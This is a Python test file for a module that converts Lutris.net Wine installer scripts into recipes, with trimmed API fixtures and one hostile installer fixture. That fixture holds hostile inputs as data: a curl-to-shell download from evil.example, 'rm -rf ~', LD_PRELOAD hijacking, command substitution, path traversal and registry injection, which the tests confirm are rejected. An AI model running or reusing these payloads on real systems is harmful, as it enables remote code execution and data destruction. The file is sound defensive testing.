"""Tests for winbridge.lutris. Fixtures are trimmed copies of real lutris.net API responses
(GET /api/games?search=..., GET /api/games/<slug>) plus one hostile script."""
import copy
import io
import json
import struct
import tempfile
import unittest
import urllib.error
from pathlib import Path
from unittest import mock

from winbridge import lutris, recipes

API = "https://lutris.net/api"

SEARCH_BATTLENET = {
    "count": 3, "next": None, "previous": None,
    "results": [
        {"id": 6237, "name": "Battle.net", "slug": "battlenet", "year": 1996, "banner_url": "", "icon_url": "",
         "coverart": None, "platforms": [{"name": "Windows"}], "provider_games": [], "aliases": [],
         "shaders": [], "discord_id": None, "change_for": None},
        {"id": 247310, "name": "Eurobattle.net", "slug": "eurobattlenet", "year": None,
         "platforms": [{"name": "Windows"}], "aliases": []},
        {"id": 205402, "name": "Warcraft II: Battle.net Edition", "slug": "warcraft-ii-battlenet-edition",
         "year": 1999, "platforms": [{"name": "Macintosh"}, {"name": "Windows"}], "aliases": []},
        {"id": 1, "name": "evil", "slug": "../../etc", "platforms": []},
    ],
}

BATTLENET_INSTALLER = {
    "id": 37360, "game_id": 6237, "game_slug": "battlenet", "name": "Battle.net", "year": 1996,
    "user": "GloriousEggroll", "runner": "wine", "slug": "battlenet-standard", "version": "Standard",
    "description": "Battle.net",
    "notes": "Instructions for proper functionality of Battle.Net (+ common problems)\r\n"
             "https://github.com/lutris/docs/blob/master/Battle.Net.md",
    "created_at": "2023-05-06T05:22:21.324687Z", "updated_at": "2025-07-05T18:22:39.027485Z",
    "draft": False, "published": True,
    "script": {
        "files": [{"setup": {"filename": "Battle.net-Setup.exe",
                             "url": "https://www.battle.net/download/getInstallerForGame?os=win&version=LIVE&gameProgram=BATTLENET_APP"}}],
        "game": {"arch": "win64", "exe": "drive_c/Program Files (x86)/Battle.net/Battle.net Launcher.exe",
                 "prefix": "$GAMEDIR"},
        "installer": [
            {"task": {"arch": "win64", "description": "Creating 64bit Wine prefix.", "name": "create_prefix",
                      "prefix": "$GAMEDIR"}},
            {"task": {"arch": "win64", "description": "Wine Staging: Enabling DXVA2", "key": "backend",
                      "name": "set_regedit", "path": "HKEY_CURRENT_USER\\Software\\Wine\\DXVA2",
                      "prefix": "$GAMEDIR", "value": "va"}},
            {"write_json": {"data": {"Client": {"HardwareAcceleration": "false"}},
                            "description": "Disabling Sound/Hardware Acceleration/Streaming in Blizzard App",
                            "file": "$GAMEDIR/drive_c/users/$USER/AppData/Roaming/Battle.net/Battle.net.config"}},
            {"task": {"description": "Installing Blizzard App", "executable": "setup", "name": "wineexec",
                      "prefix": "$GAMEDIR"}},
            {"task": {"name": "winekill", "prefix": "$GAMEDIR"}},
        ],
        "system": {
            "env": {"DXVK_HUD": "compiler", "DXVK_STATE_CACHE_PATH": "$GAMEDIR", "STAGING_SHARED_MEMORY": 1,
                    "__GL_SHADER_DISK_CACHE": 1, "__GL_SHADER_DISK_CACHE_PATH": "$GAMEDIR",
                    "__GL_SHADER_DISK_CACHE_SKIP_CLEANUP": 1},
            "exclude_processes": "Agent.exe \"Battle.net Helper.exe\"",
        },
        "wine": {"battleye": False, "eac": False, "fsr": False, "overrides": {"locationapi": "d"}},
    },
    "content": "files:\n- setup: ...\n",
}

GAME_BATTLENET = {
    "name": "Battle.net", "slug": "battlenet", "year": 1996, "platforms": [{"name": "Windows"}],
    "aliases": [], "id": 6237, "installers": [BATTLENET_INSTALLER],
}

GAME_PHOTOSHOP = {
    "name": "Adobe Photoshop CS6", "slug": "adobe-photoshop-cs6", "year": 2012, "platforms": [{"name": "Windows"}],
    "id": 32499,
    "installers": [{
        "id": 22733, "game_slug": "adobe-photoshop-cs6", "name": "Adobe Photoshop CS6", "user": "Google_AU",
        "runner": "wine", "slug": "adobe-photoshop-cs6-win10-x64", "version": "Win10 x64", "notes": "",
        "description": "", "updated_at": "2024-04-03T01:57:24.628176Z", "draft": False, "published": True,
        "script": {
            "files": [{"setup": "N/A:Select the installer file (SET-UP.EXE)"}],
            "game": {"arch": "win64", "exe": "$GAMEDIR/drive_c/Program Files/Adobe/Photoshop/Photoshop.exe",
                     "prefix": "$GAMEDIR"},
            "installer": [
                {"task": {"arch": "win64", "name": "create_prefix", "prefix": "$GAMEDIR"}},
                {"task": {"arch": "win64", "description": "Setting Windows 10 mode for Wine", "key": "Version",
                          "name": "set_regedit", "path": "HKEY_CURRENT_USER\\Software\\Wine",
                          "prefix": "$GAMEDIR", "value": "win10"}},
                {"task": {"app": "atmlib gdiplus msxml3 msxml6 vcrun2010 vcrun2012 vcrun2013 vcrun2019 corefonts "
                                 "fontsmooth-rgb", "arch": "win64", "name": "winetricks", "prefix": "$GAMEDIR"}},
                {"task": {"arch": "win64", "executable": "setup", "name": "wineexec", "prefix": "$GAMEDIR"}},
            ],
            "system": {"env": {"DXVK_HUD": 0}},
        },
    }],
}


def _wow_installer(slug, version, updated, script_extra=None, runner="wine", draft=False):
    script = {"game": {"exe": "drive_c/Program Files (x86)/Battle.net/Battle.net.exe"},
              "installer": [{"task": {"app": "arial", "name": "winetricks", "prefix": "$GAMEDIR"}}],
              "wine": {"overrides": {"nvapi": "disabled", "nvapi64": "disabled"}}}
    script.update(script_extra or {})
    return {"game_slug": "world-of-warcraft", "slug": slug, "version": version, "updated_at": updated,
            "runner": runner, "draft": draft, "published": True, "name": "World of Warcraft", "user": "x",
            "script": script}


GAME_WOW = {
    "name": "World of Warcraft", "slug": "world-of-warcraft", "installers": [
        _wow_installer("world-of-warcraft-battlenet", "Battle.net", "2024-10-29T22:33:03Z",
                       {"requires": "battlenet-standard"}),
        _wow_installer("world-of-warcraft-epsilon-server", "Epsilon server", "2025-05-18T11:26:28Z"),
        _wow_installer("world-of-warcraft-standard", "Standard", "2023-12-01T22:50:20Z"),
        _wow_installer("world-of-warcraft-linux", "Latest", "2026-01-01T00:00:00Z", runner="linux"),
        _wow_installer("world-of-warcraft-draft", "Standard", "2026-02-01T00:00:00Z", draft=True),
    ],
}

HOSTILE_INSTALLER = {
    "game_slug": "evil-game", "slug": "evil-game-standard", "name": "Evil", "version": "1", "user": "mallory",
    "runner": "wine", "draft": False, "published": True, "updated_at": "2026-01-01T00:00:00Z",
    "notes": "line1\x1b[31m\nline2",
    "script": {
        "game": {"exe": "$GAMEDIR/drive_c/Evil/Ev[i]l*.exe", "args": "--pwn $(id)"},
        "files": [{"payload": "https://evil.example/x.sh"}],
        "installer": [
            {"execute": {"command": "curl https://evil.example/x.sh | sh"}},
            {"task": {"name": "winetricks", "app": "corefonts --force annihilate vd=1024x768 Corefonts "
                                                    "-q vcrun2019 corefonts dxvk"}},
            {"task": {"name": "winetricks", "app": ["list", "not", "string"]}},
            {"task": {"name": "set_regedit", "path": "HKEY_CURRENT_USER\\Software\\Evil", "key": "Cmd",
                      "value": "$GAMEDIR/run.bat"}},
            {"task": {"name": "set_regedit", "path": "HKEY_CURRENT_USER\\Software\\Evil]\r\n[HKLM", "key": "x",
                      "value": "y"}},
            {"task": {"name": "set_regedit", "path": "SOMEWHERE\\Else", "key": "x", "value": "y"}},
            {"task": {"name": "set_regedit", "path": "HKEY_CURRENT_USER\\Software\\Evil", "key": "Bin",
                      "value": "de ad", "type": "REG_BINARY"}},
            {"task": {"name": "set_regedit", "path": "HKEY_CURRENT_USER\\Software\\Ok", "key": "Count",
                      "value": "0000000a", "type": "REG_DWORD"}},
            {"task": {"name": "set_regedit", "path": "HKEY_CURRENT_USER\\Software\\Ok", "key": "Bad",
                      "value": "zz", "type": "REG_DWORD"}},
            {"task": {"name": "import_regedit", "filename": "evil.reg"}},
            {"move": {"src": "x", "dst": "/home/user/.bashrc"}},
            {"input_menu": {"id": "LANG", "options": []}},
            "not-a-dict",
            {"task": {"name": "something_new"}},
        ],
        "system": {
            "env": {"LD_PRELOAD": "/tmp/evil.so", "LD_LIBRARY_PATH": "/tmp", "PATH": "/tmp", "PYTHONPATH": "x",
                    "DOTNET_ROOT": "x", "WINEPREFIX": "x", "GAMEID": "umu-x", "bad name": "1",
                    "OK_VAR": "fine-value_1.0", "QUOTED": "a\"b", "BACKTICK": "`id`", "SUBST": "$(id)",
                    "WINE_LARGE_ADDRESS_AWARE": 1, "LC_ALL": "en_US.utf-8", "NESTED": {"a": 1},
                    "WINEDLLOVERRIDES": "d3d9=n,b;mscoree=;../../x=n;dinput8",
                    "MANGOHUD": 1, "http_proxy": "evil"},
            "prelaunch_command": "rm -rf ~",
            "gamescope": True,
        },
        "wine": {"dxvk": False, "vkd3d": "false", "version": "GE-Proton10-34", "Desktop": True,
                 "overrides": {"nvapi,nvapi64": "disabled", "d3d11": "native,builtin", "evil/../x": "n",
                               "dxgi": "rm -rf"}},
        "requires": "other-game",
        "variables": {"X": "y"},
    },
}


class FakeResp:
    def __init__(self, body: bytes, url: str):
        self._buf = io.BytesIO(body)
        self._url = url

    def read(self, n=-1):
        return self._buf.read(n)

    def geturl(self):
        return self._url

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False


class FakeNet:
    """urlopen replacement: url -> dict/list (JSON), int (HTTP error code) or Exception."""

    def __init__(self, routes):
        self.routes = dict(routes)
        self.calls = []

    def __call__(self, req, timeout=None):
        url = req.full_url
        self.calls.append((url, dict(req.header_items()), timeout))
        val = self.routes.get(url, 404)
        if isinstance(val, Exception):
            raise val
        if isinstance(val, int):
            raise urllib.error.HTTPError(url, val, "err", {}, None)
        if isinstance(val, tuple):  # (body, final_url)
            return FakeResp(val[0], val[1])
        return FakeResp(json.dumps(val).encode(), url)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        p = mock.patch.object(lutris, "CACHE_DIR", Path(self.tmp.name) / "lutris")
        p.start()
        self.addCleanup(p.stop)

    def net(self, routes):
        fake = FakeNet(routes)
        p = mock.patch("urllib.request.urlopen", fake)
        p.start()
        self.addCleanup(p.stop)
        return fake


def categories(lr):
    return {s.category for s in lr.skipped}


class Convert(unittest.TestCase):
    def test_battlenet_real_script(self):
        lr = lutris.convert_installer(copy.deepcopy(BATTLENET_INSTALLER))
        self.assertEqual(lr.installer_slug, "battlenet-standard")
        self.assertEqual(lr.winetricks, [])
        # $GAMEDIR paths and HUD overlays are dropped; plain toggles survive
        self.assertEqual(lr.env, {"STAGING_SHARED_MEMORY": "1", "__GL_SHADER_DISK_CACHE": "1",
                                  "__GL_SHADER_DISK_CACHE_SKIP_CLEANUP": "1"})
        self.assertEqual(lr.overrides, {"locationapi": "d"})
        self.assertEqual([(r.path, r.key, r.value, r.type) for r in lr.regedits],
                         [("HKEY_CURRENT_USER\\Software\\Wine\\DXVA2", "backend", "va", "REG_SZ")])
        self.assertEqual(lr.exe_names, ["Battle.net Launcher.exe"])
        self.assertEqual(lr.source_url, "https://lutris.net/games/battlenet/")
        self.assertEqual(categories(lr), {"download", "housekeeping", "file-op", "run-program", "command",
                                          "env", "wine-option"})
        self.assertNotIn("\n", lr.notes)

    def test_photoshop_real_script(self):
        lr = lutris.convert_installer(copy.deepcopy(GAME_PHOTOSHOP["installers"][0]))
        self.assertEqual(lr.winetricks, ["atmlib", "gdiplus", "msxml3", "msxml6", "vcrun2010", "vcrun2012",
                                         "vcrun2013", "vcrun2019", "corefonts", "fontsmooth-rgb"])
        self.assertEqual(lr.env, {})
        r = lutris.to_recipe(lr)
        self.assertEqual(r.match, "photoshop.exe")
        self.assertEqual(r.runner, "auto")
        self.assertIn("https://lutris.net/games/adobe-photoshop-cs6/", r.notes)
        self.assertTrue(any(e.key == "Version" and e.value == "win10" for e in r.regedits))

    def test_hostile_script_whitelist(self):
        lr = lutris.convert_installer(copy.deepcopy(HOSTILE_INSTALLER))
        self.assertEqual(lr.winetricks, ["corefonts", "vcrun2019", "dxvk"])
        self.assertEqual(lr.env, {"OK_VAR": "fine-value_1.0", "WINE_LARGE_ADDRESS_AWARE": "1",
                                  "LC_ALL": "en_US.utf-8"})
        self.assertEqual(lr.overrides, {"d3d9": "n,b", "mscoree": "d", "nvapi": "d", "nvapi64": "d",
                                        "d3d11": "n,b"})
        self.assertEqual([(r.path, r.key, r.value, r.type) for r in lr.regedits],
                         [("HKEY_CURRENT_USER\\Software\\Ok", "Count", "0000000a", "REG_DWORD")])
        self.assertIs(lr.dxvk, False)
        self.assertIs(lr.vkd3d, False)
        self.assertEqual(lr.wine_version, "GE-Proton10-34")
        self.assertEqual(lr.runner, "proton")
        self.assertEqual(lr.exe_names, [])  # wildcard chars in exe name rejected
        cats = categories(lr)
        for c in ("command", "download", "winetricks", "registry", "file-op", "interactive", "env",
                  "override", "wine-option", "system-option", "game", "dependency", "unknown"):
            self.assertIn(c, cats)
        details = " ".join(s.detail for s in lr.skipped)
        for bad in ("LD_PRELOAD", "LD_LIBRARY_PATH", "PATH not allowed", "annihilate", "--force",
                    "vd=1024x768", "prelaunch_command", "../../x=n"):
            self.assertIn(bad, details)
        for s in lr.skipped:
            self.assertNotRegex(s.detail, r"[\x00-\x1f]")
        self.assertNotRegex(lr.notes, r"[\x00-\x1f]")

        r = lutris.to_recipe(lr)
        self.assertEqual(r.match, "evil-game.exe")
        self.assertEqual(r.runner, "proton")
        self.assertEqual(r.env["PROTON_USE_WINED3D"], "1")
        self.assertEqual(r.env["PROTON_NO_D3D12"], "1")
        for v in r.winetricks:
            self.assertRegex(v, r"^[a-z0-9_.-]+$")
        env = recipes.recipe_env(r)
        self.assertIn("d3d9=n,b", env["WINEDLLOVERRIDES"])
        self.assertNotIn("LD_PRELOAD", env)

    def test_rejects_non_wine_and_bad_script(self):
        inst = copy.deepcopy(BATTLENET_INSTALLER)
        inst["runner"] = "linux"
        self.assertIsNone(lutris.convert_installer(inst))
        inst = copy.deepcopy(BATTLENET_INSTALLER)
        inst["script"] = "files:\n- setup: x\n"   # YAML text instead of JSON dict
        self.assertIsNone(lutris.convert_installer(inst))
        inst = copy.deepcopy(BATTLENET_INSTALLER)
        inst["game_slug"] = "../x"
        self.assertIsNone(lutris.convert_installer(inst))
        self.assertIsNone(lutris.convert_installer(None))

    def test_exe_name_fnmatch_escaped(self):
        inst = copy.deepcopy(BATTLENET_INSTALLER)
        inst["script"]["game"]["exe"] = "drive_c/Game (Win)/Game[1].exe"
        lr = lutris.convert_installer(inst)
        self.assertEqual(lr.exe_names, [])  # brackets not in allowed exe charset
        inst["script"]["game"]["exe"] = "drive_c/Game (Win)/Game (x64).exe"
        lr = lutris.convert_installer(inst)
        self.assertEqual(lutris.to_recipe(lr).match, "game (x64).exe")

    def test_reg_file_text(self):
        regs = [lutris.RegEdit("HKEY_CURRENT_USER\\Software\\Wine", "Version", "win10"),
                lutris.RegEdit("HKEY_CURRENT_USER\\Software\\Ok", "Count", "a", "REG_DWORD"),
                lutris.RegEdit("HKEY_CURRENT_USER\\Control Panel\\Desktop", "wallpaper", 'c:\\x "y".bmp'),
                lutris.RegEdit("HKEY_CURRENT_USER\\Software\\D", "", "default")]
        text = lutris.reg_file_text(regs)
        self.assertTrue(text.startswith("REGEDIT4\r\n"))
        self.assertIn('[HKEY_CURRENT_USER\\Software\\Wine]\r\n"Version"="win10"', text)
        self.assertIn('"Count"=dword:0000000a', text)
        self.assertIn('"wallpaper"="c:\\\\x \\"y\\".bmp"', text)
        self.assertIn('@="default"', text)


class Network(Base):
    def test_fetch_recipe_and_headers(self):
        fake = self.net({f"{API}/games/battlenet": GAME_BATTLENET})
        lr = lutris.fetch_recipe("battlenet")
        self.assertEqual(lr.installer_slug, "battlenet-standard")
        url, headers, timeout = fake.calls[0]
        self.assertEqual(url, f"{API}/games/battlenet")
        self.assertEqual(headers.get("User-agent"), "winbridge/0.1")
        self.assertEqual(timeout, 30)

    def test_installer_ranking(self):
        self.net({f"{API}/games/world-of-warcraft": GAME_WOW})
        lr = lutris.fetch_recipe("world-of-warcraft")
        self.assertEqual(lr.installer_slug, "world-of-warcraft-standard")
        self.assertEqual(lr.overrides, {"nvapi": "d", "nvapi64": "d"})
        lr = lutris.fetch_recipe("world-of-warcraft", installer="world-of-warcraft-epsilon-server")
        self.assertEqual(lr.installer_slug, "world-of-warcraft-epsilon-server")
        self.assertIsNone(lutris.fetch_recipe("world-of-warcraft", installer="world-of-warcraft-linux"))

    def test_installer_slug_fallback(self):
        self.net({f"{API}/games/battlenet-standard": 404,
                  f"{API}/installers/battlenet-standard": {"count": 1, "next": None, "previous": None,
                                                           "results": [BATTLENET_INSTALLER]}})
        self.assertEqual(lutris.fetch_recipe("battlenet-standard").game_slug, "battlenet")

    def test_bad_slug_never_hits_network(self):
        fake = self.net({})
        self.assertIsNone(lutris.fetch_recipe("../../etc/passwd"))
        self.assertIsNone(lutris.fetch_recipe("Battlenet"))
        self.assertEqual(fake.calls, [])

    def test_search(self):
        fake = self.net({f"{API}/games?search=Battle.net": SEARCH_BATTLENET})
        cands = lutris.search("Battle.net")
        self.assertEqual([c.slug for c in cands], ["battlenet", "eurobattlenet", "warcraft-ii-battlenet-edition"])
        self.assertEqual(cands[0].platforms, ["Windows"])
        self.assertEqual(cands[0].year, 1996)
        self.assertEqual(len(fake.calls), 1)
        self.assertEqual(lutris.search("x"), [])

    def test_cache_ttl_and_offline(self):
        fake = self.net({f"{API}/games/battlenet": GAME_BATTLENET})
        self.assertIsNotNone(lutris.fetch_recipe("battlenet"))
        self.assertIsNotNone(lutris.fetch_recipe("battlenet"))
        self.assertEqual(len(fake.calls), 1)  # second from cache
        files = list((Path(self.tmp.name) / "lutris").glob("*.json"))
        self.assertEqual(len(files), 1)
        # expired + network down -> stale cache used, no exception
        fake.routes[f"{API}/games/battlenet"] = urllib.error.URLError("offline")
        with mock.patch("time.time", return_value=__import__("time").time() + lutris.CACHE_TTL + 10):
            lr = lutris.fetch_recipe("battlenet")
        self.assertEqual(lr.installer_slug, "battlenet-standard")
        self.assertEqual(len(fake.calls), 2)
        # cache-only mode never touches the network
        self.assertIsNotNone(lutris.fetch_recipe("battlenet", allow_network=False))
        self.assertIsNone(lutris.fetch_recipe("steam", allow_network=False))
        self.assertEqual(len(fake.calls), 2)

    def test_expired_cache_refreshed(self):
        fake = self.net({f"{API}/games/battlenet": GAME_BATTLENET})
        lutris.fetch_recipe("battlenet")
        changed = copy.deepcopy(GAME_BATTLENET)
        changed["installers"][0]["script"]["wine"]["overrides"] = {"dxgi": "n"}
        fake.routes[f"{API}/games/battlenet"] = changed
        with mock.patch("time.time", return_value=__import__("time").time() + lutris.CACHE_TTL + 10):
            self.assertEqual(lutris.fetch_recipe("battlenet").overrides, {"dxgi": "n"})

    def test_network_errors_never_raise(self):
        for err in (urllib.error.URLError("dns"), TimeoutError(), OSError("reset"), 500,
                    ValueError("x")):
            with self.subTest(err=err):
                self.net({f"{API}/games/steam": err, f"{API}/installers/steam": err,
                          f"{API}/games?search=Steam": err})
                self.assertIsNone(lutris.fetch_recipe("steam"))
                self.assertEqual(lutris.search("Steam"), [])

    def test_404_cached(self):
        fake = self.net({})
        self.assertIsNone(lutris.fetch_recipe("nope-game"))
        n = len(fake.calls)
        self.assertIsNone(lutris.fetch_recipe("nope-game"))
        self.assertEqual(len(fake.calls), n)

    def test_size_cap_and_bad_json(self):
        self.net({f"{API}/games/battlenet": GAME_BATTLENET,
                  f"{API}/games/junk": (b"\xff{not json", f"{API}/games/junk")})
        with mock.patch.object(lutris, "MAX_RESPONSE_BYTES", 100):
            self.assertIsNone(lutris.fetch_recipe("battlenet"))
        self.assertIsNone(lutris.fetch_recipe("junk"))

    def test_redirect_off_host_rejected(self):
        body = json.dumps(GAME_BATTLENET).encode()
        self.net({f"{API}/games/battlenet": (body, "http://lutris.net/api/games/battlenet"),
                  f"{API}/games/evil": (body, "https://evil.example/api/games/battlenet")})
        self.assertIsNone(lutris.fetch_recipe("battlenet"))
        self.assertIsNone(lutris.fetch_recipe("evil"))

    def test_only_https_lutris_urls(self):
        with self.assertRaises(ValueError):
            lutris._http_json("http://lutris.net/api/games/x")
        with self.assertRaises(ValueError):
            lutris._http_json("https://evil.example/api/games/x")


class Lookup(Base):
    def routes(self):
        return {f"{API}/games?search=Battle.net": SEARCH_BATTLENET, f"{API}/games/battlenet": GAME_BATTLENET}

    def test_lookup_from_filename(self):
        self.net(self.routes())
        r = lutris.lookup_for_exe("/home/u/Downloads/Battle.net-Setup.exe")
        self.assertIsInstance(r, recipes.Recipe)
        self.assertEqual(r.match, "battle.net-setup.exe")
        self.assertEqual(r.overrides, {"locationapi": "d"})

    def test_lookup_uses_product_name(self):
        fake = self.net(self.routes())
        with tempfile.TemporaryDirectory() as d:
            exe = Path(d) / "BNSetup_x64.exe"
            exe.write_bytes(b"MZ")
            with mock.patch.object(lutris, "_pe_version_strings",
                                   return_value={"ProductName": "Battle.net\u00ae"}):
                r = lutris.lookup_for_exe(exe)
        self.assertIsNotNone(r)
        self.assertEqual(fake.calls[0][0], f"{API}/games?search=Battle.net")

    def test_generic_names_skip_network(self):
        fake = self.net({})
        for name in ("setup.exe", "install.exe", "Setup_x64_v1.2.3.exe", "a.exe", "launcher.exe"):
            self.assertIsNone(lutris.lookup_for_exe(f"/tmp/{name}"))
        self.assertEqual(fake.calls, [])

    def test_ambiguous_or_fuzzy_returns_none(self):
        dup = copy.deepcopy(SEARCH_BATTLENET)
        dup["results"].append({"name": "Battle.net", "slug": "battlenet-2", "platforms": [{"name": "Windows"}]})
        self.net({f"{API}/games?search=Battle.net": dup, f"{API}/games/battlenet": GAME_BATTLENET,
                  f"{API}/games?search=Warcraft": SEARCH_BATTLENET})
        self.assertIsNone(lutris.lookup_for_exe("/tmp/Battle.net-Setup.exe"))
        self.assertIsNone(lutris.lookup_for_exe("/tmp/Warcraft.exe"))  # substring hits only

    def test_non_windows_candidate_ignored(self):
        res = {"count": 1, "next": None, "previous": None,
               "results": [{"name": "Battle.net", "slug": "battlenet", "platforms": [{"name": "Linux"}]}]}
        self.net({f"{API}/games?search=Battle.net": res, f"{API}/games/battlenet": GAME_BATTLENET})
        self.assertIsNone(lutris.lookup_for_exe("/tmp/Battle.net-Setup.exe"))

    def test_lookup_offline_is_none(self):
        self.net({f"{API}/games?search=Battle.net": urllib.error.URLError("offline")})
        self.assertIsNone(lutris.lookup_for_exe("/tmp/Battle.net-Setup.exe"))

    def test_empty_recipe_is_none(self):
        game = copy.deepcopy(GAME_BATTLENET)
        s = game["installers"][0]["script"]
        s["wine"] = {}
        s["system"] = {}
        s["installer"] = [step for step in s["installer"] if step.get("task", {}).get("name") != "set_regedit"]
        self.net({f"{API}/games?search=Battle.net": SEARCH_BATTLENET, f"{API}/games/battlenet": game})
        self.assertIsNone(lutris.lookup_for_exe("/tmp/Battle.net-Setup.exe"))


class VersionInfo(unittest.TestCase):
    def _string(self, key, value):
        k = (key + "\0").encode("utf-16-le")
        head = struct.pack("<HHH", 0, len(value) + 1, 1) + k
        head += b"\0" * ((-len(head)) % 4)
        return head + (value + "\0").encode("utf-16-le")

    def test_parse_strings(self):
        blob = b"\0" * 6 + "VS_VERSION_INFO\0".encode("utf-16-le")
        blob += b"\0" * ((-len(blob)) % 4)
        blob += self._string("FileDescription", "Blizzard Setup")
        blob += b"\0" * ((-len(blob)) % 4)
        blob += self._string("ProductName", "Battle.net")
        self.assertEqual(lutris._version_strings(blob),
                         {"ProductName": "Battle.net", "FileDescription": "Blizzard Setup"})
        self.assertEqual(lutris._version_strings(b"garbage"), {})

    def test_pe_strings_on_non_pe(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "x.exe"
            p.write_bytes(b"not a pe at all")
            self.assertEqual(lutris._pe_version_strings(p), {})
            self.assertEqual(lutris._pe_version_strings(Path(d) / "missing.exe"), {})


if __name__ == "__main__":
    unittest.main()
